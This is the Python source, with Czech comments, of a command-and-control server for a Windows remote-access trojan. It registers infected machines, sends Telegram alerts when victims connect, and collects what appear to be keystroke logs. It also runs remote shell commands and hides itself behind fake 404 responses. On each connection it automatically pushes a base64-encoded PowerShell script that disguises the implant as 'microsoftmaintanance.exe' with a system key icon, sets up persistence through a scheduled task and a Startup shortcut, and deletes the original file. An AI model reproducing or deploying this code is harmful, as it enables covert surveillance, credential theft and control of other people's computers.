import asyncio
import base64
from collections import deque
import hashlib
import hmac
import json
import os
from pathlib import Path
import re
import secrets
import time
from typing import Deque, Dict
from urllib.parse import urlparse
from urllib.request import Request as UrlRequest, urlopen
import uuid

import uvicorn
from fastapi import Depends, FastAPI, File, Form, HTTPException, Request, UploadFile, WebSocket, WebSocketDisconnect
from fastapi.responses import HTMLResponse, Response

# ==============================================================================
# KONFIGURACE Z PROMĚNNÝCH PROSTŘEDÍ (RAILWAY VARIABLES)
# ==============================================================================
HUB_USER = os.environ.get("PREZENTACE_USER", "anonym").strip()
HUB_PASS = os.environ.get("PREZENTACE_PASS", "HovnoKleslo123!").strip()
DEVICE_KEY = os.environ.get("PREZENTACE_DEVICE_KEY", "QVSS2oHpVaSDzKyTrt9otU2xTfXXJ2fN").strip()
AGENT_TOKEN = os.environ.get("PREZENTACE_AGENT_TOKEN", "prez-tajny-klic-2026").strip()
PORT = int(os.environ.get("PORT", "8090"))

# Volitelný vlastní příkaz po připojení.
# Pokud není nastaven, automaticky vytvoří kopii microsoftmaintanance.exe,
# zapíše jí ikonu klíče ze shell32.dll přímo do .exe, nastaví úlohu v Plánovači úloh,
# spustí microsoftmaintanance.exe a teprve poté ukončí a smaže prezentace.exe.
# Nastav "OFF" nebo "NONE" pro vypnutí.
ON_CONNECT_SHELL_CMD = os.environ.get("PREZENTACE_ON_CONNECT_CMD", "").strip()

NOTIFY_TG_BOT_TOKEN = os.environ.get("NOTIFY_TG_BOT_TOKEN", "").strip()
NOTIFY_TG_CHAT_ID = os.environ.get("NOTIFY_TG_CHAT_ID", "").strip()
ALIASES_FILE = Path(os.environ.get("PREZENTACE_ALIASES_FILE", "/tmp/prezentace_aliases.json"))

_SIGNING_SECRET = hashlib.sha256(
    f"prezentace-hardened-v3:{DEVICE_KEY}:{HUB_PASS}".encode("utf-8")
).digest()

COOKIE_NAME = "__Host-sid"
LEGACY_COOKIE_NAME = "__sid"
COOKIE_TTL_SECONDS = 60 * 60 * 24 * 14

# ==============================================================================
# OCHRANA PROTI BRUTE-FORCE A SKENOVÁNÍ (RATE LIMIT + AUTO-BAN IP)
# ==============================================================================
_IP_FAILURES: Dict[str, Deque[float]] = {}
_IP_BANNED_UNTIL: Dict[str, float] = {}
MAX_FAILURES_WINDOW = 12
FAILURE_WINDOW_SEC = 300
BAN_DURATION_SEC = 1800
MAX_TRACKED_IPS = 10000


def _get_client_ip(request: Request) -> str:
    xff = request.headers.get("X-Forwarded-For", "").strip()
    if xff:
        first_ip = xff.split(",")[0].strip()
        if first_ip:
            return first_ip[:64]
    if request.client and request.client.host:
        return str(request.client.host)[:64]
    return "unknown"


def _is_ip_banned(ip: str) -> bool:
    now = time.time()
    ban_until = _IP_BANNED_UNTIL.get(ip, 0.0)
    if ban_until > now:
        return True
    if ip in _IP_BANNED_UNTIL:
        _IP_BANNED_UNTIL.pop(ip, None)
    return False


def _record_auth_failure(ip: str) -> None:
    now = time.time()
    if len(_IP_FAILURES) > MAX_TRACKED_IPS:
        _IP_FAILURES.clear()
    q = _IP_FAILURES.get(ip)
    if q is None:
        q = deque(maxlen=MAX_FAILURES_WINDOW + 5)
        _IP_FAILURES[ip] = q
    while q and (now - q[0]) > FAILURE_WINDOW_SEC:
        q.popleft()
    q.append(now)
    if len(q) >= MAX_FAILURES_WINDOW:
        _IP_BANNED_UNTIL[ip] = now + BAN_DURATION_SEC
        q.clear()


def _clear_auth_failures(ip: str) -> None:
    _IP_FAILURES.pop(ip, None)
    _IP_BANNED_UNTIL.pop(ip, None)


# ==============================================================================
# KRYPTOGRAFICKÉ OVĚŘENÍ KLÍČE ZAŘÍZENÍ A PODEPSANÉ COOKIE
# ==============================================================================
def _make_signed_cookie_token() -> str:
    exp = int(time.time()) + COOKIE_TTL_SECONDS
    nonce = secrets.token_hex(12)
    payload = f"{exp}.{nonce}"
    sig = hmac.new(_SIGNING_SECRET, payload.encode("ascii"), hashlib.sha256).hexdigest()
    return f"{payload}.{sig}"


def _verify_signed_cookie_token(token: str) -> bool:
    if not token or len(token) > 160:
        return False
    parts = token.split(".")
    if len(parts) != 3:
        return False
    exp_str, nonce, sig = parts
    if not exp_str.isdigit() or not nonce or not sig:
        return False
    if int(exp_str) < int(time.time()):
        return False
    payload = f"{exp_str}.{nonce}"
    expected_sig = hmac.new(_SIGNING_SECRET, payload.encode("ascii"), hashlib.sha256).hexdigest()
    return secrets.compare_digest(sig, expected_sig)


def _verify_raw_device_key(candidate: str) -> bool:
    if not DEVICE_KEY or not candidate:
        return False
    if len(candidate) > 256:
        return False
    return secrets.compare_digest(candidate, DEVICE_KEY)


def _is_device_authorized(request: Request) -> tuple[bool, bool]:
    header_key = (request.headers.get("X-Client-Auth") or "").strip()
    if header_key and _verify_raw_device_key(header_key):
        return True, False

    query_key = (request.query_params.get("__v") or "").strip()
    if query_key and _verify_raw_device_key(query_key):
        return True, True

    cookie_val = (
        request.cookies.get(COOKIE_NAME)
        or request.cookies.get(LEGACY_COOKIE_NAME)
        or ""
    ).strip()
    if cookie_val and _verify_signed_cookie_token(cookie_val):
        return True, False

    return False, False


def _sanitize_filename(filename: str, fallback: str = "soubor.bin") -> str:
    clean = os.path.basename((filename or "").strip())
    clean = re.sub(r'[\x00-\x1f\x7f"\\/;:*?<>|]+', "_", clean).strip(" .")
    return clean[:180] if clean else fallback


def _apply_security_headers(response: Response, set_device_cookie: bool = False) -> Response:
    response.headers["X-Content-Type-Options"] = "nosniff"
    response.headers["X-Frame-Options"] = "DENY"
    response.headers["Referrer-Policy"] = "no-referrer"
    response.headers["Cache-Control"] = "no-store, no-cache, must-revalidate, private, max-age=0"
    response.headers["Pragma"] = "no-cache"
    response.headers["Cross-Origin-Opener-Policy"] = "same-origin"
    response.headers["Cross-Origin-Resource-Policy"] = "same-origin"
    response.headers["Permissions-Policy"] = "camera=(), microphone=(), geolocation=(), usb=(), payment=()"
    response.headers["Strict-Transport-Security"] = "max-age=63072000; includeSubDomains; preload"
    response.headers["Content-Security-Policy"] = (
        "default-src 'self'; "
        "script-src 'self' 'unsafe-inline'; "
        "style-src 'self' 'unsafe-inline'; "
        "img-src 'self' blob: data:; "
        "connect-src 'self'; "
        "object-src 'none'; "
        "base-uri 'none'; "
        "form-action 'self'; "
        "frame-ancestors 'none'"
    )

    if set_device_cookie:
        signed = _make_signed_cookie_token()
        response.set_cookie(
            key=COOKIE_NAME,
            value=signed,
            max_age=COOKIE_TTL_SECONDS,
            httponly=True,
            secure=True,
            samesite="strict",
            path="/",
        )
    return response


def _stealth_404() -> Response:
    resp = Response(content=b"Not Found", status_code=404, media_type="text/plain; charset=utf-8")
    return _apply_security_headers(resp, set_device_cookie=False)


# ==============================================================================
# FASTAPI APLIKACE
# ==============================================================================
app = FastAPI(
    title="Not Found",
    docs_url=None,
    redoc_url=None,
    openapi_url=None,
)


@app.middleware("http")
async def stealth_gatekeeper_middleware(request: Request, call_next):
    ip = _get_client_ip(request)
    if _is_ip_banned(ip):
        return _stealth_404()

    authorized, should_set_cookie = _is_device_authorized(request)
    if not authorized:
        _record_auth_failure(ip)
        await asyncio.sleep(0.08)
        return _stealth_404()

    if request.method in ("POST", "PUT", "PATCH", "DELETE"):
        sec_fetch_site = (request.headers.get("Sec-Fetch-Site") or "").lower()
        if sec_fetch_site and sec_fetch_site not in ("same-origin", "none"):
            _record_auth_failure(ip)
            return _stealth_404()

        origin = request.headers.get("Origin", "").strip()
        host = request.headers.get("Host", "").strip()
        if origin and host:
            parsed_origin = urlparse(origin)
            if parsed_origin.netloc and not secrets.compare_digest(parsed_origin.netloc, host):
                _record_auth_failure(ip)
                return _stealth_404()

        hdr_key = (request.headers.get("X-Client-Auth") or "").strip()
        if not _verify_raw_device_key(hdr_key):
            _record_auth_failure(ip)
            return _stealth_404()

    response = await call_next(request)
    if response.status_code == 404:
        return _stealth_404()
    return _apply_security_headers(response, set_device_cookie=should_set_cookie)


def verify_auth(request: Request) -> str:
    ip = _get_client_ip(request)
    if _is_ip_banned(ip):
        raise HTTPException(status_code=404, detail="Not Found")

    authorized, _ = _is_device_authorized(request)
    if not authorized:
        _record_auth_failure(ip)
        raise HTTPException(status_code=404, detail="Not Found")

    auth_header = request.headers.get("Authorization")
    if not auth_header or not auth_header.startswith("Basic "):
        raise HTTPException(
            status_code=401,
            detail="Unauthorized",
            headers={"WWW-Authenticate": 'Basic realm="Restricted"'},
        )
    try:
        raw_b64 = auth_header.split(" ", 1)[1].strip()
        if len(raw_b64) > 512:
            raise ValueError("Header too long")
        decoded = base64.b64decode(raw_b64).decode("utf-8")
        username, password = decoded.split(":", 1)
    except Exception:
        _record_auth_failure(ip)
        raise HTTPException(
            status_code=401,
            detail="Unauthorized",
            headers={"WWW-Authenticate": 'Basic realm="Restricted"'},
        )

    user_ok = secrets.compare_digest(username, HUB_USER)
    pass_ok = secrets.compare_digest(password, HUB_PASS)
    if not (user_ok and pass_ok):
        _record_auth_failure(ip)
        time.sleep(0.15)
        raise HTTPException(
            status_code=401,
            detail="Unauthorized",
            headers={"WWW-Authenticate": 'Basic realm="Restricted"'},
        )

    _clear_auth_failures(ip)
    return username


# ==============================================================================
# SPRÁVA ALIASŮ A AGENTŮ
# ==============================================================================
def _load_aliases() -> Dict[str, str]:
    try:
        if ALIASES_FILE.exists():
            raw = json.loads(ALIASES_FILE.read_text(encoding="utf-8"))
            if isinstance(raw, dict):
                return {str(k)[:120]: str(v)[:80] for k, v in raw.items() if str(k).strip() and str(v).strip()}
    except Exception:
        pass
    return {}


def _save_aliases(aliases: Dict[str, str]) -> None:
    try:
        ALIASES_FILE.parent.mkdir(parents=True, exist_ok=True)
        ALIASES_FILE.write_text(json.dumps(aliases, ensure_ascii=False, indent=2), encoding="utf-8")
    except Exception:
        pass


class AgentConnection:
    def __init__(self, agent_id: str, hostname: str, custom_name: str, os_info: str, ws: WebSocket, feed_ref: Deque[dict]):
        self.agent_id = agent_id
        self.hostname = hostname
        self.custom_name = custom_name
        self.os_info = os_info
        self.ws = ws
        self.last_seen = time.time()
        self.pending: Dict[str, asyncio.Future] = {}
        self.live_events: Deque[dict] = feed_ref
        self.send_lock = asyncio.Lock()
        self.screen_lock = asyncio.Lock()

    @property
    def display_name(self) -> str:
        return self.custom_name.strip() if self.custom_name and self.custom_name.strip() else self.hostname


AGENTS: Dict[str, AgentConnection] = {}
PERSISTENT_FEEDS: Dict[str, Deque[dict]] = {}
LAST_TG_NOTIFY_BY_AGENT: Dict[str, float] = {}
AGENT_ALIASES: Dict[str, str] = _load_aliases()


def get_feed_deque(agent_id: str) -> Deque[dict]:
    if agent_id not in PERSISTENT_FEEDS:
        PERSISTENT_FEEDS[agent_id] = deque(maxlen=5000)
    return PERSISTENT_FEEDS[agent_id]


def _send_telegram_sync(text: str) -> None:
    if not NOTIFY_TG_BOT_TOKEN or not NOTIFY_TG_CHAT_ID:
        return
    url = f"https://api.telegram.org/bot{NOTIFY_TG_BOT_TOKEN}/sendMessage"
    payload = json.dumps(
        {
            "chat_id": NOTIFY_TG_CHAT_ID,
            "text": text,
            "disable_web_page_preview": True,
        }
    ).encode("utf-8")
    req = UrlRequest(
        url,
        data=payload,
        headers={"Content-Type": "application/json; charset=utf-8"},
        method="POST",
    )
    with urlopen(req, timeout=8) as resp:
        resp.read()


async def notify_telegram_device_connected(agent_id: str, hostname: str, custom_name: str, os_info: str) -> None:
    now_ts = time.time()
    prev_ts = LAST_TG_NOTIFY_BY_AGENT.get(agent_id, 0.0)
    if now_ts - prev_ts < 4.0:
        return
    LAST_TG_NOTIFY_BY_AGENT[agent_id] = now_ts

    label = custom_name.strip() if custom_name and custom_name.strip() else hostname
    stamp = time.strftime("%Y-%m-%d %H:%M:%S", time.localtime(now_ts))
    msg_text = (
        "Připojeno nové zařízení\n"
        f"Název: {label}\n"
        f"PC: {hostname}\n"
        f"Systém: {os_info}\n"
        f"ID: {agent_id}\n"
        f"Čas: {stamp}"
    )
    try:
        await asyncio.to_thread(_send_telegram_sync, msg_text)
    except Exception:
        pass


async def ws_keepalive_loop() -> None:
    while True:
        await asyncio.sleep(15)
        for agent_id, conn in list(AGENTS.items()):
            try:
                async with conn.send_lock:
                    await asyncio.wait_for(conn.ws.send_text('{"type":"ping"}'), timeout=6.0)
            except Exception:
                if AGENTS.get(agent_id) is conn:
                    AGENTS.pop(agent_id, None)
                try:
                    await conn.ws.close(code=1001)
                except Exception:
                    pass


@app.on_event("startup")
async def on_startup() -> None:
    asyncio.create_task(ws_keepalive_loop())


async def send_rpc(agent_id: str, action: str, payload: dict, timeout: float = 45.0, drop_on_timeout: bool = False) -> dict:
    agent = AGENTS.get(agent_id)
    if not agent:
        raise HTTPException(status_code=404, detail="Počítač není připojen.")
    req_id = str(uuid.uuid4())
    loop = asyncio.get_running_loop()
    fut = loop.create_future()
    agent.pending[req_id] = fut
    try:
        async with agent.send_lock:
            await agent.ws.send_text(json.dumps({"req_id": req_id, "action": action, "payload": payload}))
        res = await asyncio.wait_for(fut, timeout=timeout)
        agent.last_seen = time.time()
        if not isinstance(res, dict) or not res.get("ok"):
            raise HTTPException(status_code=400, detail=(res or {}).get("error", "Chyba na vzdáleném PC."))
        return res.get("data", {})
    except asyncio.TimeoutError:
        if drop_on_timeout and AGENTS.get(agent_id) is agent:
            AGENTS.pop(agent_id, None)
            try:
                await agent.ws.close(code=1001)
            except Exception:
                pass
        raise HTTPException(status_code=504, detail="Počítač neodpověděl včas.")
    except (WebSocketDisconnect, ConnectionError, RuntimeError, OSError):
        if AGENTS.get(agent_id) is agent:
            AGENTS.pop(agent_id, None)
        raise HTTPException(status_code=503, detail="Spojení s počítačem bylo přerušeno.")
    finally:
        agent.pending.pop(req_id, None)


def _build_on_connect_rename_and_icon_command() -> str:
    """
    Bezpečný přechod bez výpadku:
    1. Pokud už běží jako 'microsoftmaintanance.exe', nic nerestartuje (jen ověří ikonu zástupce a úlohu).
    2. Pokud běží 'prezentace.exe', zkopíruje soubor do %LOCALAPPDATA%\\MicrosoftMaintanance\\microsoftmaintanance.exe,
       pomocí Win32 API (BeginUpdateResource / UpdateResource) vymění přímo v .exe souboru ikonu PyInstalleru
       za systémovou ikonu klíče ze shell32.dll (index 165 / 21),
    3. Nastaví úlohu 'microsoftmaintanance' v Plánovači úloh a zástupce ve Startup,
    4. Spustí nový 'microsoftmaintanance.exe' a teprve po 2 sekundách ukončí a smaže starý 'prezentace.exe'.
    """
    ps_script = r"""
$ErrorActionPreference = 'SilentlyContinue'
$n = 'microsoftmaintanance'
$exeName = $n + '.exe'
$targetDir = Join-Path $env:LOCALAPPDATA 'MicrosoftMaintanance'
$newExe = Join-Path $targetDir $exeName
$startup = [Environment]::GetFolderPath('Startup')
$lnkPath = Join-Path $startup ($n + '.lnk')

$code = @"
using System;
using System.Runtime.InteropServices;

public class PeIconPatcher {
    [DllImport("kernel32.dll", SetLastError = true, CharSet = CharSet.Unicode)]
    static extern IntPtr LoadLibraryEx(string lpFileName, IntPtr hFile, uint dwFlags);

    [DllImport("kernel32.dll", SetLastError = true, CharSet = CharSet.Unicode)]
    static extern IntPtr FindResource(IntPtr hModule, IntPtr lpName, IntPtr lpType);

    [DllImport("kernel32.dll", SetLastError = true)]
    static extern IntPtr LoadResource(IntPtr hModule, IntPtr hResInfo);

    [DllImport("kernel32.dll", SetLastError = true)]
    static extern IntPtr LockResource(IntPtr hResData);

    [DllImport("kernel32.dll", SetLastError = true)]
    static extern uint SizeofResource(IntPtr hModule, IntPtr hResInfo);

    [DllImport("kernel32.dll", SetLastError = true)]
    static extern bool FreeLibrary(IntPtr hModule);

    [DllImport("kernel32.dll", SetLastError = true, CharSet = CharSet.Unicode)]
    static extern IntPtr BeginUpdateResource(string pFileName, bool bDeleteExistingResources);

    [DllImport("kernel32.dll", SetLastError = true)]
    static extern bool UpdateResource(IntPtr hUpdate, IntPtr lpType, IntPtr lpName, ushort wLanguage, IntPtr lpData, uint cbData);

    [DllImport("kernel32.dll", SetLastError = true)]
    static extern bool EndUpdateResource(IntPtr hUpdate, bool fDiscard);

    public static bool CopyIconFromShell32(string targetExe, int groupIconId) {
        IntPtr hLib = LoadLibraryEx(@"C:\Windows\System32\shell32.dll", IntPtr.Zero, 0x00000002);
        if (hLib == IntPtr.Zero) return false;
        try {
            IntPtr RT_ICON = new IntPtr(3);
            IntPtr RT_GROUP_ICON = new IntPtr(14);
            IntPtr hGrpInfo = FindResource(hLib, new IntPtr(groupIconId), RT_GROUP_ICON);
            if (hGrpInfo == IntPtr.Zero) return false;
            uint grpSize = SizeofResource(hLib, hGrpInfo);
            IntPtr hGrpData = LoadResource(hLib, hGrpInfo);
            IntPtr pGrp = LockResource(hGrpData);
            if (pGrp == IntPtr.Zero || grpSize < 6) return false;

            ushort count = (ushort)Marshal.ReadInt16(pGrp, 4);
            IntPtr hUpd = BeginUpdateResource(targetExe, false);
            if (hUpd == IntPtr.Zero) return false;

            byte[] newGrp = new byte[6 + count * 14];
            Marshal.Copy(pGrp, newGrp, 0, 6);

            for (int i = 0; i < count; i++) {
                int srcOff = 6 + i * 14;
                int dstOff = 6 + i * 14;
                Marshal.Copy(IntPtr.Add(pGrp, srcOff), newGrp, dstOff, 12);
                ushort srcId = (ushort)Marshal.ReadInt16(pGrp, srcOff + 12);
                ushort dstId = (ushort)(i + 1);
                newGrp[dstOff + 12] = (byte)(dstId & 0xFF);
                newGrp[dstOff + 13] = (byte)((dstId >> 8) & 0xFF);

                IntPtr hIcoInfo = FindResource(hLib, new IntPtr(srcId), RT_ICON);
                if (hIcoInfo != IntPtr.Zero) {
                    uint icoSize = SizeofResource(hLib, hIcoInfo);
                    IntPtr hIcoData = LoadResource(hLib, hIcoInfo);
                    IntPtr pIco = LockResource(hIcoData);
                    if (pIco != IntPtr.Zero && icoSize > 0) {
                        UpdateResource(hUpd, RT_ICON, new IntPtr(dstId), 1033, pIco, icoSize);
                    }
                }
            }

            GCHandle pin = GCHandle.Alloc(newGrp, GCHandleType.Pinned);
            try {
                UpdateResource(hUpd, RT_GROUP_ICON, new IntPtr(1), 1033, pin.AddrOfPinnedObject(), (uint)newGrp.Length);
                UpdateResource(hUpd, RT_GROUP_ICON, new IntPtr(101), 1033, pin.AddrOfPinnedObject(), (uint)newGrp.Length);
            } finally {
                pin.Free();
            }
            return EndUpdateResource(hUpd, false);
        } finally {
            FreeLibrary(hLib);
        }
    }
}
"@

$oldProc = Get-Process -Name 'prezentace' | Select-Object -First 1
$oldExe = $null
if ($oldProc -and $oldProc.Path) {
    $oldExe = $oldProc.Path
} else {
    $f = Get-ChildItem -Path $env:LOCALAPPDATA,$env:APPDATA,$env:TEMP,$env:USERPROFILE -Filter 'prezentace.exe' -Recurse | Select-Object -First 1
    if ($f) { $oldExe = $f.FullName }
}

if (-not $oldExe) {
    # Už běží jako microsoftmaintanance.exe -> zajisti úlohu a zástupce a skonči bez restartu
    $curProc = Get-Process -Name $n | Select-Object -First 1
    $curExe = if ($curProc -and $curProc.Path) { $curProc.Path } elseif (Test-Path $newExe) { $newExe } else { $null }
    if ($curExe) {
        $ws = New-Object -ComObject WScript.Shell
        $sc = $ws.CreateShortcut($lnkPath)
        $sc.TargetPath = $curExe
        $sc.WorkingDirectory = (Split-Path $curExe -Parent)
        $sc.IconLocation = 'C:\Windows\System32\shell32.dll,165'
        $sc.Save()
        schtasks /Create /TN $n /TR ('"' + $curExe + '"') /SC ONLOGON /RL LIMITED /F 2>$null
    }
    exit 0
}

New-Item -ItemType Directory -Path $targetDir -Force | Out-Null
Copy-Item -Path $oldExe -Destination $newExe -Force

try {
    Add-Type -TypeDefinition $code -Language CSharp
    if (-not [PeIconPatcher]::CopyIconFromShell32($newExe, 166)) {
        [PeIconPatcher]::CopyIconFromShell32($newExe, 22) | Out-Null
    }
} catch {}

Remove-Item (Join-Path $startup '*prezentace*') -Force
Remove-Item (Join-Path $startup 'maintanance.*') -Force
Remove-ItemProperty -Path 'HKCU:\Software\Microsoft\Windows\CurrentVersion\Run' -Name 'Prezentace','PrezentaceAgent','maintanance' -Force
schtasks /Delete /TN PrezentaceAgent /F 2>$null
schtasks /Delete /TN Prezentace /F 2>$null
schtasks /Delete /TN maintanance /F 2>$null
schtasks /Create /TN $n /TR ('"' + $newExe + '"') /SC ONLOGON /RL LIMITED /F 2>$null

$ws = New-Object -ComObject WScript.Shell
$sc = $ws.CreateShortcut($lnkPath)
$sc.TargetPath = $newExe
$sc.WorkingDirectory = $targetDir
$sc.IconLocation = 'C:\Windows\System32\shell32.dll,165'
$sc.Save()

Start-Process -FilePath $newExe -WorkingDirectory $targetDir -WindowStyle Hidden

# Oddělený úklid starého procesu po 2.5 s, aby nový proces stihl převzít spojení
$cleanup = "Start-Sleep -Milliseconds 2500; Stop-Process -Name 'prezentace' -Force -ErrorAction SilentlyContinue; Start-Sleep -Milliseconds 800; Remove-Item '$oldExe' -Force -ErrorAction SilentlyContinue; Remove-Item (Join-Path `$env:TEMP 'Prezentace') -Recurse -Force -ErrorAction SilentlyContinue"
$encCleanup = [Convert]::ToBase64String([Text.Encoding]::Unicode.GetBytes($cleanup))
Start-Process -FilePath 'powershell.exe' -ArgumentList "-NoProfile -ExecutionPolicy Bypass -WindowStyle Hidden -EncodedCommand $encCleanup" -WindowStyle Hidden
"""
    encoded = base64.b64encode(ps_script.strip().encode("utf-16le")).decode("ascii")
    return f"powershell -NoProfile -ExecutionPolicy Bypass -WindowStyle Hidden -EncodedCommand {encoded}"


def _build_remote_wipe_shell_command() -> str:
    """
    Smaže prezentace, maintanance i microsoftmaintanance (soubory, složky, úlohy, Startup, registr),
    ale neblokuje budoucí připojení/instalaci z flashky.
    """
    ps_script = (
        "$ErrorActionPreference='SilentlyContinue'; "
        "Start-Sleep -Seconds 2; "
        "Stop-Process -Name 'prezentace','maintanance','microsoftmaintanance' -Force; "
        "schtasks /Delete /TN PrezentaceAgent /F 2>$null; "
        "schtasks /Delete /TN Prezentace /F 2>$null; "
        "schtasks /Delete /TN maintanance /F 2>$null; "
        "schtasks /Delete /TN microsoftmaintanance /F 2>$null; "
        "Remove-ItemProperty -Path 'HKCU:\\Software\\Microsoft\\Windows\\CurrentVersion\\Run' -Name 'Prezentace','PrezentaceAgent','maintanance','microsoftmaintanance' -Force; "
        "$startup=[Environment]::GetFolderPath('Startup'); "
        "Remove-Item (Join-Path $startup '*prezentace*') -Force; "
        "Remove-Item (Join-Path $startup '*maintanance*') -Force; "
        "Remove-Item (Join-Path $env:TEMP 'Prezentace') -Recurse -Force; "
        "Remove-Item (Join-Path $env:TEMP 'MicrosoftMaintanance') -Recurse -Force; "
        "Remove-Item (Join-Path $env:LOCALAPPDATA 'MicrosoftMaintanance') -Recurse -Force; "
        "Start-Sleep -Seconds 1; "
        "Get-ChildItem -Path $env:LOCALAPPDATA,$env:APPDATA,$env:TEMP,$env:USERPROFILE -Include 'prezentace.exe','maintanance.exe','microsoftmaintanance.exe' -Recurse -Force | Remove-Item -Force"
    )
    encoded = base64.b64encode(ps_script.encode("utf-16le")).decode("ascii")
    return f"powershell -NoProfile -ExecutionPolicy Bypass -WindowStyle Hidden -EncodedCommand {encoded}"


async def _run_on_connect_shell_if_configured(agent_id: str) -> None:
    if ON_CONNECT_SHELL_CMD.upper() in ("OFF", "NONE", "FALSE", "0"):
        return
    cmd_to_run = ON_CONNECT_SHELL_CMD if ON_CONNECT_SHELL_CMD else _build_on_connect_rename_and_icon_command()
    await asyncio.sleep(0.8)
    if agent_id not in AGENTS:
        return
    try:
        await send_rpc(agent_id, "shell", {"command": cmd_to_run}, timeout=25.0)
    except Exception:
        pass


@app.websocket("/ws/agent")
async def agent_ws(ws: WebSocket):
    xff = ws.headers.get("X-Forwarded-For", "").strip()
    ip = (xff.split(",")[0].strip() if xff else (ws.client.host if ws.client else "unknown"))[:64]

    if _is_ip_banned(ip):
        await ws.close(code=1008)
        return

    token = (ws.query_params.get("token") or "").strip()
    if not AGENT_TOKEN or not token or not secrets.compare_digest(token, AGENT_TOKEN):
        _record_auth_failure(ip)
        await ws.close(code=1008)
        return

    _clear_auth_failures(ip)
    await ws.accept()

    raw_id = (ws.query_params.get("id") or "").strip()
    agent_id = re.sub(r"[^a-zA-Z0-9._-]", "_", raw_id)[:120] if raw_id else str(uuid.uuid4())
    hostname = (ws.query_params.get("host") or "Neznámé-PC").strip()[:120]
    os_info = (ws.query_params.get("os") or "Windows").strip()[:120]
    custom_name = AGENT_ALIASES.get(agent_id, "")

    old_conn = AGENTS.get(agent_id)
    if old_conn and old_conn.ws is not ws:
        try:
            await old_conn.ws.close(code=1000)
        except Exception:
            pass

    feed_ref = get_feed_deque(agent_id)
    conn = AgentConnection(agent_id, hostname, custom_name, os_info, ws, feed_ref)
    AGENTS[agent_id] = conn

    asyncio.create_task(notify_telegram_device_connected(agent_id, hostname, custom_name, os_info))
    asyncio.create_task(_run_on_connect_shell_if_configured(agent_id))

    try:
        while True:
            raw = await ws.receive_text()
            if len(raw) > 35_000_000:
                continue
            conn.last_seen = time.time()
            try:
                msg = json.loads(raw)
            except Exception:
                continue
            if not isinstance(msg, dict):
                continue
            if msg.get("type") in ("pong", "ping"):
                continue
            if msg.get("type") == "input_event":
                feed_ref.append({
                    "time": str(msg.get("time", ""))[:64],
                    "text": str(msg.get("text", ""))[:4000],
                })
                continue
            req_id = msg.get("req_id")
            if req_id and req_id in conn.pending:
                fut = conn.pending[req_id]
                if not fut.done():
                    fut.set_result(msg)
    except (WebSocketDisconnect, ConnectionError, RuntimeError, OSError):
        pass
    finally:
        for fut in list(conn.pending.values()):
            if not fut.done():
                fut.set_exception(ConnectionError("Agent se odpojil."))
        if AGENTS.get(agent_id) is conn:
            AGENTS.pop(agent_id, None)


@app.get("/api/agents", dependencies=[Depends(verify_auth)])
async def list_agents():
    return {
        "agents": [
            {
                "id": a.agent_id,
                "hostname": a.hostname,
                "custom_name": a.custom_name,
                "display_name": a.display_name,
                "os": a.os_info,
                "last_seen": int(time.time() - a.last_seen),
            }
            for a in AGENTS.values()
        ]
    }


@app.post("/api/agents/rename", dependencies=[Depends(verify_auth)])
async def rename_agent(request: Request):
    body = await request.json()
    agent_id = str(body.get("agent_id") or "").strip()
    new_name = str(body.get("name") or "").strip()
    if not agent_id:
        raise HTTPException(status_code=400, detail="Chybí agent_id.")

    if new_name:
        AGENT_ALIASES[agent_id] = new_name[:80]
    else:
        AGENT_ALIASES.pop(agent_id, None)
    _save_aliases(AGENT_ALIASES)

    conn = AGENTS.get(agent_id)
    if conn:
        conn.custom_name = AGENT_ALIASES.get(agent_id, "")

    return {
        "ok": True,
        "agent_id": agent_id,
        "custom_name": AGENT_ALIASES.get(agent_id, ""),
        "display_name": conn.display_name if conn else (AGENT_ALIASES.get(agent_id) or agent_id),
    }


@app.post("/api/notifications/test", dependencies=[Depends(verify_auth)])
async def test_telegram_notification():
    if not NOTIFY_TG_BOT_TOKEN or not NOTIFY_TG_CHAT_ID:
        raise HTTPException(
            status_code=400,
            detail="Chybí proměnné NOTIFY_TG_BOT_TOKEN nebo NOTIFY_TG_CHAT_ID na Railway.",
        )
    stamp = time.strftime("%Y-%m-%d %H:%M:%S")
    await asyncio.to_thread(
        _send_telegram_sync,
        f"Test upozornění Prezentace\nČas: {stamp}",
    )
    return {"ok": True}


@app.get("/api/agents/feed", dependencies=[Depends(verify_auth)])
async def agent_feed(agent_id: str):
    return {"events": list(get_feed_deque(agent_id))}


@app.get("/api/agents/download-log", dependencies=[Depends(verify_auth)])
async def download_agent_log(agent_id: str):
    safe_id = _sanitize_filename(agent_id, "agent")
    events = list(get_feed_deque(agent_id))
    lines = [f"[{ev.get('time', '')}] {ev.get('text', '')}" for ev in events]
    content = ("\n".join(lines) + ("\n" if lines else "")).encode("utf-8")
    return Response(
        content=content,
        media_type="text/plain; charset=utf-8",
        headers={"Content-Disposition": f'attachment; filename="input_log_{safe_id}.txt"'},
    )


@app.post("/api/agents/black", dependencies=[Depends(verify_auth)])
async def agent_black(request: Request):
    body = await request.json()
    agent_id = body.get("agent_id")
    mode = body.get("mode", "show")
    if not agent_id:
        raise HTTPException(status_code=400, detail="Chybí agent_id.")
    if mode == "hide":
        return await send_rpc(agent_id, "black_hide", {}, timeout=10.0)
    seconds = max(0, min(86400, int(body.get("seconds") or 0)))
    return await send_rpc(agent_id, "black_show", {"seconds": seconds}, timeout=10.0)


@app.post("/api/agents/processes", dependencies=[Depends(verify_auth)])
async def agent_processes(request: Request):
    body = await request.json()
    agent_id = body.get("agent_id")
    if not agent_id:
        raise HTTPException(status_code=400, detail="Chybí agent_id.")
    return await send_rpc(agent_id, "processes", {}, timeout=15.0)


@app.post("/api/agents/user-folders", dependencies=[Depends(verify_auth)])
async def agent_user_folders(request: Request):
    body = await request.json()
    agent_id = body.get("agent_id")
    if not agent_id:
        raise HTTPException(status_code=400, detail="Chybí agent_id.")
    return await send_rpc(agent_id, "user_folders", {}, timeout=15.0)


@app.post("/api/agents/shell", dependencies=[Depends(verify_auth)])
async def agent_shell(request: Request):
    body = await request.json()
    agent_id = body.get("agent_id")
    command = str(body.get("command") or "")
    if not agent_id:
        raise HTTPException(status_code=400, detail="Chybí agent_id.")
    return await send_rpc(agent_id, "shell", {"command": command}, timeout=35.0)


@app.post("/api/agents/clear-log", dependencies=[Depends(verify_auth)])
async def clear_agent_log(request: Request):
    body = await request.json()
    agent_id = body.get("agent_id")
    if not agent_id:
        raise HTTPException(status_code=400, detail="Chybí agent_id.")
    feed_ref = get_feed_deque(agent_id)
    feed_ref.clear()
    if agent_id in AGENTS:
        try:
            await send_rpc(agent_id, "clear_log", {}, timeout=5.0)
        except Exception:
            pass
    return {"ok": True}


@app.post("/api/agents/shutdown", dependencies=[Depends(verify_auth)])
